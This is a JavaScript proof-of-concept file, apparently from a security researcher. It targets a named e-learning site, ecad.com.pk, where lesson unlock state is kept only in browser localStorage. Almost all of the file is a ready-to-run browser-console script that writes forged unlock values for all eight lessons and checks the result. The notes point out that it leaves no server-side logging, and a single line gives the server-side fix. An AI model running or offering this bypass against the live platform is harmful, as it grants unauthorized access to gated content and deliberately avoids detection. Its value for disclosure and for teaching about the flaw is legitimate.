// ============================================================
// Proof of Concept: Client-Side Access Control Bypass
// Target:          ecad.com.pk/com/cyber2426
// Vulnerability:   Broken Access Control (OWASP A01:2021)
// CWE:             CWE-602 Client-Side Enforcement of
//                  Server-Side Security
// Researcher:      Aryan-804
// Date:            2026
// ============================================================

// ------------------------------------------------------------
// DESCRIPTION:
// Lesson unlock state is stored entirely in localStorage with
// no server-side validation. Modifying these values directly
// grants full course access without completing lessons or
// entering access codes.
// ------------------------------------------------------------

// ------------------------------------------------------------
// STEP 1 — Recon: Read current localStorage state
// ------------------------------------------------------------
console.log("[*] Current unlock state:");
console.log(localStorage.getItem('ecad_ct_training_submitted_r4_unlocked'));
console.log("[*] Current lesson pointer:");
console.log(localStorage.getItem('ecad_ct_training_submitted_r4_current'));

// ------------------------------------------------------------
// STEP 2 — Exploit: Unlock all 8 lessons
// ------------------------------------------------------------
console.log("[*] Injecting unlock state for all lessons...");

let unlockPayload = {};
for (let i = 1; i <= 8; i++) {
    unlockPayload[i] = true;
}

localStorage.setItem(
    'ecad_ct_training_submitted_r4_unlocked',
    JSON.stringify(unlockPayload)
);

localStorage.setItem(
    'ecad_ct_training_submitted_r4_current',
    "8"
);

// ------------------------------------------------------------
// STEP 3 — Verify: Confirm values were written
// ------------------------------------------------------------
let verify = JSON.parse(
    localStorage.getItem('ecad_ct_training_submitted_r4_unlocked')
);

let allUnlocked = Object.keys(verify).length === 8 &&
                  Object.values(verify).every(v => v === true);

if (allUnlocked) {
    console.log("[+] SUCCESS — All 8 lessons unlocked");
    console.log("[+] Payload written:", JSON.stringify(verify));
    console.log("[*] Reload the page to access all content");
} else {
    console.log("[-] Something went wrong — verify manually");
    console.log("[-] Current state:", JSON.stringify(verify));
}

// ------------------------------------------------------------
// STEP 4 — Cleanup function (optional — restore original state)
// ------------------------------------------------------------
function restoreOriginalState() {
    localStorage.setItem(
        'ecad_ct_training_submitted_r4_unlocked',
        JSON.stringify({"1": true})
    );
    localStorage.setItem(
        'ecad_ct_training_submitted_r4_current',
        "2"
    );
    console.log("[*] State restored to original");
}

// Call restoreOriginalState() to undo — not called by default
// restoreOriginalState();

// ------------------------------------------------------------
// NOTES:
// - No external tools required — browser console only
// - No server requests generated — zero server-side logging
// - Works for any authenticated user on the platform
// - Fix: validate lesson access server-side on every page load
// ------------------------------------------------------------
